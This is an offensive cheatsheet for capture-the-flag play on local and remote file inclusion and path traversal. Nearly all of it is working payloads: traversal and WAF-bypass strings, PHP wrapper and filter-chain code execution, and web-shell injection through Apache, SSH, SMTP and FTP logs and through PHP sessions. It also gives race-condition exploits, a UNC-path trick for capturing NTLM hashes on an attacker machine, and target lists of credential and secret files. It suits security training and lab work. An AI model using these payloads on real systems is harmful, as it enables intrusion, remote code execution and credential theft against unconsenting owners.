# LFI / RFI & Path Traversal Master Cheatsheet — CTF Edition
> Full offensive reference · PHP Filter Chains · Race Conditions · Log Poisoning · Exotic Bypasses

---

## TABLE OF CONTENTS
1. [Basic Path Traversal & Detection](#1-basic-path-traversal--detection)
2. [Filter & WAF Bypasses](#2-filter--waf-bypasses)
   - 2.1 Encoding & Double Encoding
   - 2.2 Framework Specific (Java, Node, Python)
   - 2.3 Truncation & Null Bytes
3. [PHP Wrappers (`php://`)](#3-php-wrappers-php)
   - 3.1 `php://filter` (File Read)
   - 3.2 `php://input` & `data://` (RCE)
   - 3.3 `expect://`, `phar://`, `zip://`
4. [The Ultimate PHP Filter Chain (LFI to RCE without files)](#4-the-ultimate-php-filter-chain-lfi-to-rce-without-files)
   - 4.1 How it works (Iconv & Base64)
   - 4.2 Building Characters (The Oracle)
   - 4.3 Full Payload Example (RCE)
5. [LFI to RCE: Log Poisoning](#5-lfi-to-rce-log-poisoning)
   - 5.1 Apache / Nginx (access.log / error.log)
   - 5.2 SSH (`/var/log/auth.log`)
   - 5.3 SMTP / Mail (`/var/mail/`, `/var/log/mail.log`)
   - 5.4 VSFTPD & FTP Logs
6. [LFI to RCE: `/proc/` File System](#6-lfi-to-rce-proc-file-system)
   - 6.1 `/proc/self/environ`
   - 6.2 `/proc/self/fd/` (File Descriptor brute-forcing)
   - 6.3 `/proc/self/cmdline` & Others
7. [LFI to RCE: PHP Session Poisoning](#7-lfi-to-rce-php-session-poisoning)
8. [LFI to RCE: Race Conditions (The Hard Stuff)](#8-lfi-to-rce-race-conditions-the-hard-stuff)
   - 8.1 PHP `phpinfo()` LFI (InsomniaSec)
   - 8.2 Nginx Temporary Files (`/var/lib/nginx/client_body`)
   - 8.3 PHP Upload Temp Files (`/tmp/phpXXXXXX`)
9. [Windows Specific LFI & Path Traversal](#9-windows-specific-lfi--path-traversal)
   - 9.1 UNC Paths & NTLM Relay
   - 9.2 DOS Device Paths & Alternate Data Streams
10. [Massive Target File List (Linux)](#10-massive-target-file-list-linux)
11. [Massive Target File List (Windows)](#11-massive-target-file-list-windows)
12. [Tooling & Automation Commands](#12-tooling--automation-commands)

---

## 1. Basic Path Traversal & Detection

### Detection Probes
When encountering any parameter like `?file=`, `?page=`, `?doc=`, `?lang=`, or REST paths like `/api/v1/download/file`:

```text
/etc/passwd
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
../../../../../../../../etc/passwd
../../../../../../../../../etc/passwd
../../../../../../../../../../etc/passwd
../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../etc/passwd
```
*Always go deep. 10-15 layers is safe.*

**Absolute Paths:**
```text
/etc/passwd
/var/www/html/index.php
/opt/app/config.yaml
```

**Testing for extensions appended by the server:**
If the server does `include($_GET['file'] . ".php");`:
- `?file=../../../../etc/passwd`  -> fails (`/etc/passwd.php` doesn't exist)
- Fix via Null Byte (PHP < 5.3.4): `?file=../../../../etc/passwd%00`
- Fix via wrappers: `?file=php://filter/resource=../../../../etc/passwd` (sometimes works)
- Fix via truncation (PHP < 5.3): `?file=../../../../etc/passwd..............................`

---

## 2. Filter & WAF Bypasses

### 2.1 Encoding & Double Encoding

**URL Encoding:**
```text
../  ->  %2e%2e%2f
..\  ->  %2e%2e%5c
/    ->  %2f
\    ->  %5c
```

**Double URL Encoding (Bypasses decoding WAFs before reaching the backend):**
```text
../  ->  %252e%252e%252f
..\  ->  %252e%252e%255c
/    ->  %252f
\    ->  %255c
```

**16-bit Unicode Encoding:**
```text
.    ->  %u002e
/    ->  %u2215
\    ->  %u2216
```

**Overlong UTF-8 Encoding:**
```text
.    ->  %c0%2e   or  %e0%40%ae   or  %c0ae
/    ->  %c0%af   or  %e0%80%af   or  %c0af
\    ->  %c0%5c   or  %c0%80%5c
```

### 2.2 Framework Specific (Java, Node, Python)

**Java / Spring Boot / Tomcat:**
Java normalizes paths differently. The semicolon `;` is treated as a path parameter delimiter.
```text
..;/
..;/..;/..;/etc/passwd
/api/v1/download/..;/..;/..;/etc/passwd
/api/v1/download/.;/.;/.;/etc/passwd

%2e%2e%3b%2f%2e%2e%3b%2f%2e%2e%3b%2fetc%2fpasswd

# Tomcat specific bypasses (CVE-2020-1938 Ghostcat related pathings):
/WEB-INF/web.xml
/META-INF/context.xml
```

**Node.js / Express:**
Node's `path.join()` or `path.resolve()` will evaluate `..` even if not separated by exact slashes sometimes.
If URL decoded:
```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

**Nginx off-by-slash (Alias Traversal):**
If Nginx is configured like:
```nginx
location /static {
    alias /var/www/app/static/;
}
```
Payload: `GET /static../etc/passwd`
Resolves to: `/var/www/app/static/../etc/passwd` -> `/var/www/app/etc/passwd`

### 2.3 Truncation & Null Bytes

**Null Byte Injection (PHP < 5.3.4, Java < 7, Perl, C/C++ backends):**
```text
../../../etc/passwd%00
../../../etc/passwd\x00
```

**Path Truncation (PHP < 5.3):**
PHP used to truncate paths longer than 4096 bytes.
```text
?file=../../../etc/passwd................................................[x4096]
?file=../../../etc/passwd./././././././././././././././././././././././.[x4096]
```

**Filter evasion by stripped sequences:**
If the WAF removes `../`, you can use nested sequences so that when one is removed, the remaining string forms `../`!
```text
..././
....//
....\/
.../.\/
....\\\\
```
Example: `....//....//....//etc/passwd` -> WAF removes `../` -> `../../etc/passwd`

---

## 3. PHP Wrappers (`php://`)

PHP Wrappers are the most abused feature in Web CTFs for LFI. They allow reading files, executing code, and manipulating streams.

### 3.1 `php://filter` (File Read)

If the server does `include($_GET['file']);`, reading a `.php` file directly will *execute* it instead of showing the source code.
To read the source code of `index.php`, we encode it to base64 before it's included.

**Base64 Encode (Standard):**
```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=index.php
```

**ROT13 Encode:**
```text
php://filter/string.rot13/resource=index.php
```

**String Stripping (If base64 is blocked):**
```text
php://filter/string.strip_tags/resource=index.php
```

**Multiple Filters Chained:**
```text
php://filter/read=string.rot13|convert.base64-encode/resource=index.php
```

**Bypassing specific filters (e.g. `convert.base64-encode` is regex blocked):**
```text
php://filter/zlib.deflate|convert.base64-encode/resource=index.php
php://filter/convert.iconv.utf-8.utf-16|convert.iconv.utf-16.utf-8/resource=index.php
```

### 3.2 `php://input` & `data://` (RCE)

If `allow_url_include = On` in `php.ini` (Rare in modern CTFs, but always test):

**`php://input`:**
Takes the raw POST body and executes it.
```http
POST /index.php?page=php://input HTTP/1.1
Host: target.com
Content-Length: 26

<?php system('cat /flag'); ?>
```

**`data://` wrapper:**
```text
data://text/plain,<?php system('id');?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+
```

### 3.3 `expect://`, `phar://`, `zip://`

**`expect://` (Requires expect extension - very rare):**
```text
expect://id
```

**`phar://` (LFI to Object Deserialization RCE):**
If you can upload a file (even an image `.jpg`), you can upload a malicious PHAR archive and trigger deserialization.
```text
phar://path/to/uploaded/image.jpg/test.txt
```
*(See deserialization cheatsheet for generating the PHAR)*

**`zip://` (Extracting shells from uploaded ZIPs):**
If you upload a ZIP file containing `shell.php` but the server renamed the zip to `upload.jpg`.
```text
zip://path/to/upload.jpg#shell.php
```
*(Note: `#` must be URL encoded as `%23`)*
```text
zip://path/to/upload.jpg%23shell.php
```

---

## 4. The Ultimate PHP Filter Chain (LFI to RCE without files)

If `allow_url_include = Off` and you **cannot** upload any files, and log poisoning is impossible, you can STILL get RCE using **PHP Filter Chains**.
Discovered by *synacktiv*, this abuses the `iconv` filter to generate arbitrary base64 strings character by character out of thin air, which are then decoded and executed.

### 4.1 How it works (Iconv & Base64)

The payload structure looks like this:
```text
php://filter/
  <junk_generation> |
  <char_1_generation> |
  <char_2_generation> |
  ... |
  <char_N_generation> |
  convert.base64-decode /
  resource=php://memory
```
We start with a base string (e.g., `php://memory` or the content of `index.php`), clear it, and then use specific `convert.iconv.*` transformations that reliably produce specific characters due to encoding errors or shifts.

### 4.2 Building Characters (The Oracle)

This requires a script to generate.
*Tool:* [PHP_Filter_Chain_Generator](https://github.com/synacktiv/php_filter_chain_generator)

To give you an idea of how complex a single character generation is:

**Generating the letter 'P':**
```text
convert.iconv.UTF8.CSISO2022KR|convert.iconv.MACUK.UCS2MAC|convert.iconv.UTF8.SHIFTJISX0213
```

**Generating the letter 'D':**
```text
convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2MAC
```

### 4.3 Full Payload Example (RCE)

To generate the payload `<?php system('id'); ?>` (which is `PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` in base64), the filter chain is extremely long.

**Generation Command:**
```bash
python3 php_filter_chain_generator.py --chain '<?php system("id"); ?>'
```

**The resulting payload (abbreviated for sanity, actual is ~3000 chars):**
```text
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.iconv.MACUK.UCS2MAC|convert.iconv.UTF8.SHIFTJISX0213|convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2MAC|...[hundreds of iconv chains]...|convert.base64-decode/resource=php://temp
```

*CTF Tip:* Always try `php://filter/convert.base64-decode/resource=data://text/plain,PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOz8+` first. If `data://` is blocked, ONLY THEN use the massive Iconv filter chain to build the shell dynamically.

---

## 5. LFI to RCE: Log Poisoning

If you can include a file, and you can control the contents of that file, you have RCE. Log poisoning is injecting PHP code into a log file, then including the log file.

### 5.1 Apache / Nginx (access.log / error.log)

**Target Paths:**
```text
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/httpd/access_log
/var/log/nginx/access.log
/var/log/nginx/error.log
/usr/local/apache/log/access_log
/usr/local/apache2/log/access_log
/var/log/apache/access.log
```

**Execution:**
1. Connect via Netcat or Burp.
2. Send a request with PHP code in the `User-Agent` header (because User-Agents are logged).
```http
GET / HTTP/1.1
Host: target.com
User-Agent: <?php system($_GET['c']); ?>
```
3. Exploit LFI:
```text
?file=../../../../var/log/apache2/access.log&c=id
```
*(Warning: Do not mess up the PHP syntax in the log file, or the entire log file will break and fail to execute)*

### 5.2 SSH (`/var/log/auth.log`)

**Target Paths:**
```text
/var/log/auth.log
/var/log/secure
```

**Execution:**
1. SSH into the target using the PHP payload as the username.
```bash
ssh '<?php system($_GET["c"]); ?>'@target.com
```
2. The SSH daemon logs the failed login attempt (and the username) into `/var/log/auth.log`.
3. Exploit LFI:
```text
?file=../../../../var/log/auth.log&c=cat%20/flag
```

### 5.3 SMTP / Mail (`/var/mail/`, `/var/log/mail.log`)

**Target Paths:**
```text
/var/mail/www-data
/var/mail/root
/var/spool/mail/www-data
/var/log/mail.log
```

**Execution:**
1. Connect to the SMTP port (25).
```bash
telnet target.com 25
HELO domain.com
MAIL FROM: <attacker@domain.com>
RCPT TO: <www-data>
DATA
<?php system($_GET['c']); ?>
.
QUIT
```
2. Include `/var/mail/www-data`.

### 5.4 VSFTPD & FTP Logs

If FTP is running, you can log in with a malicious username.
```bash
ftp target.com
Name: <?php system($_GET['c']); ?>
```
Include: `/var/log/vsftpd.log` or `/var/log/xferlog`

---

## 6. LFI to RCE: `/proc/` File System

Linux everything-is-a-file paradigm is incredibly dangerous with LFI.

### 6.1 `/proc/self/environ`

Contains the environment variables of the running process. In CGI setups, HTTP headers (like `HTTP_USER_AGENT`) are passed as environment variables.

**Execution:**
1. Set `User-Agent: <?php system($_GET['c']); ?>`
2. Include `?file=../../../../proc/self/environ&c=id`

*(Note: Modern PHP-FPM / FastCGI setups often do not populate HTTP headers in `/proc/self/environ` anymore, but old CGI setups do).*

### 6.2 `/proc/self/fd/` (File Descriptor brute-forcing)

When a file is opened, Linux assigns it a file descriptor (a number).
If you upload a file, or send a massive POST request, PHP creates a temporary file. While the request is processing, that temp file has a file descriptor.

**Execution:**
1. Send a POST request with the PHP payload and a massive body (to delay execution).
2. Concurrently, brute force the LFI to include `/proc/self/fd/1`, `/proc/self/fd/2`, ..., `/proc/self/fd/50`.
3. If you hit the FD corresponding to your POST body temp file, you get RCE.

### 6.3 `/proc/self/cmdline` & Others

- `/proc/self/cmdline`: Shows the command used to start the process.
- `/proc/version`: OS Version info.
- `/proc/net/tcp`: Active network connections (hex encoded IPs).
- `/proc/net/arp`: ARP table.
- `/proc/sched_debug`: Detailed process scheduling (leaks process names).

---

## 7. LFI to RCE: PHP Session Poisoning

If the application uses PHP sessions (`session_start()`) and stores user input in the session (e.g., `$_SESSION['username'] = $_POST['user']`).

**Target Paths (Default PHP Session paths):**
```text
/var/lib/php/sessions/sess_<PHPSESSID>
/var/lib/php5/sess_<PHPSESSID>
/tmp/sess_<PHPSESSID>
/tmp/sessions/sess_<PHPSESSID>
```

**Execution:**
1. Get your session cookie: `PHPSESSID=123456789abcdef`
2. Update your profile/username to: `<?php system($_GET['c']); ?>`
3. The session file `/tmp/sess_123456789abcdef` now contains the serialized payload.
4. Include: `?file=../../../../tmp/sess_123456789abcdef&c=id`

---

## 8. LFI to RCE: Race Conditions (The Hard Stuff)

### 8.1 PHP `phpinfo()` LFI (InsomniaSec)

If you have an LFI and you can access a `phpinfo()` page.

**The Flaw:**
When you send a multipart/form-data POST request (file upload) to *any* PHP script, PHP writes the file to `/tmp/phpXXXXXX` *before* the script executes. At the end of the request, PHP deletes the temp file.
Normally, you can't include this file because you don't know its random name, and it's deleted too fast.
However, `phpinfo()` outputs the `$_FILES` array, which contains the randomly generated `/tmp/phpXXXXXX` path!

**Execution:**
1. Send a massive file upload to `phpinfo.php` (padding it heavily so it takes time to transmit).
2. The response from `phpinfo.php` streams back in chunks.
3. Your exploit reads the stream, extracts the `/tmp/phpXXXXXX` path from the HTML.
4. *Before* the initial request finishes (and the file is deleted), your exploit fires a concurrent request to the LFI vulnerability: `?file=/tmp/phpXXXXXX`.
5. BOOM. RCE.

*Tool:* [LFI with PHPInfo Tool by jcjc](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion/phpinfolfi.py)

### 8.2 Nginx Temporary Files (`/var/lib/nginx/client_body`)

If the target uses Nginx as a reverse proxy, and you send a request body larger than `client_body_buffer_size`, Nginx writes the body to a temp file.

**Target Paths:**
```text
/var/lib/nginx/client_body/0000000001
/var/tmp/nginx/client_body/0000000001
/tmp/client_body_temp/0000000001
```

**Execution:**
1. Send a POST request with the shell.
2. Bruteforce the 10-digit Nginx temp file name via the LFI while the connection is kept alive.

### 8.3 PHP Upload Temp Files (`/tmp/phpXXXXXX`)

Even without `phpinfo()`, if you can upload a massive file and brute force the 6-character alphanumeric suffix of `/tmp/phpXXXXXX` via LFI concurrently, you can win the race.
*Complexity: Extremely high due to 62^6 combinations. Usually requires a local file inclusion vulnerability that leaks the path, or crashing PHP so the temp file isn't deleted.*

**Crashing PHP to prevent temp file deletion:**
If you can trigger a segfault in PHP (e.g., via deeply nested arrays or specific buggy functions) *during* the file upload handling, the script crashes and the `/tmp/phpXXXXXX` file remains permanently! Then you just brute force the name at your leisure.

---

## 9. Windows Specific LFI & Path Traversal

### 9.1 UNC Paths & NTLM Relay

On Windows, PHP/Java functions often accept Universal Naming Convention (UNC) paths. This allows you to force the Windows server to authenticate to your attacker machine!

**Payload:**
```text
?file=\\10.0.0.5\share\test.txt
```

**Execution:**
1. Run `Responder` on your attacker machine (`10.0.0.5`).
2. Send the payload.
3. The Windows server reaches out to your IP via SMB.
4. Capture the NetNTLMv2 hash in Responder, crack it, or relay it.

### 9.2 DOS Device Paths & Alternate Data Streams

**DOS Device Names (Bypassing filters):**
Windows treats certain device names as absolute paths, regardless of extensions.
```text
\\.\C:\Windows\win.ini
\\?\C:\Windows\win.ini
```

**Alternate Data Streams (ADS):**
Bypassing extension checks. If the server appends `.txt` to your input:
```text
?file=C:\Windows\win.ini::$DATA
```
Resolves to `C:\Windows\win.ini::$DATA.txt`, but Windows ignores the `.txt` because it reads the primary data stream of `win.ini`.

---

## 10. Massive Target File List (Linux)

When you have a blind LFI or need to prove impact.

**User & System Info:**
```text
/etc/passwd
/etc/shadow
/etc/group
/etc/issue
/etc/os-release
/etc/hostname
/etc/hosts
/etc/crontab
/etc/fstab
/root/.bash_history
/home/user/.bash_history
/home/user/.ssh/id_rsa
/home/user/.ssh/authorized_keys
/root/.ssh/id_rsa
```

**Network & Configs:**
```text
/etc/resolv.conf
/etc/networks
/etc/network/interfaces
/etc/sysconfig/network
/proc/net/tcp
/proc/net/arp
/etc/nginx/nginx.conf
/etc/apache2/apache2.conf
/etc/apache2/sites-available/000-default.conf
/etc/httpd/conf/httpd.conf
/opt/lampp/conf/httpd.conf
/etc/php/7.4/apache2/php.ini
/etc/php/8.1/fpm/php.ini
```

**Docker & Kubernetes Environment:**
```text
/.dockerenv
/run/secrets/kubernetes.io/serviceaccount/token
/run/secrets/kubernetes.io/serviceaccount/namespace
/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

**Common Web App Configs:**
```text
/var/www/html/wp-config.php
/var/www/html/config.php
/var/www/html/.env
/var/www/html/application/config/database.php
/var/www/html/.git/config
/var/www/html/.git/HEAD
/opt/app/.env
```

---

## 11. Massive Target File List (Windows)

```text
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\Windows\system.ini
C:\Windows\repair\SAM
C:\Windows\repair\system
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SYSTEM
C:\Windows\System32\config\SECURITY
C:\Windows\Panther\unattend.xml
C:\Windows\Panther\unattended.xml
C:\inetpub\wwwroot\web.config
C:\xampp\apache\conf\httpd.conf
C:\xampp\php\php.ini
C:\Program Files\Apache Group\Apache\conf\httpd.conf
C:\Users\Administrator\NTUser.dat
C:\Users\Administrator\Desktop\flag.txt
```

---

## 12. Tooling & Automation Commands

```bash
# Ffuf - Fuzzing for LFI using SecLists
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u "http://TARGET.com/index.php?page=FUZZ" -c -v

# DotDotPwn - Intelligent Path Traversal Fuzzer
dotdotpwn -m http -h TARGET.com -M GET -d 10 -f /etc/passwd -O -q

# LFI Suite
git clone https://github.com/D35m0nd142/LFISuite.git
python lfisuite.py

# PHP Filter Chain Generator (Synacktiv)
git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system("id"); ?>'

# Curl quick check with wrapper
curl -s "http://TARGET.com/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

---
*Built for extreme CTF scenarios. All payloads are for authorized security testing only.*
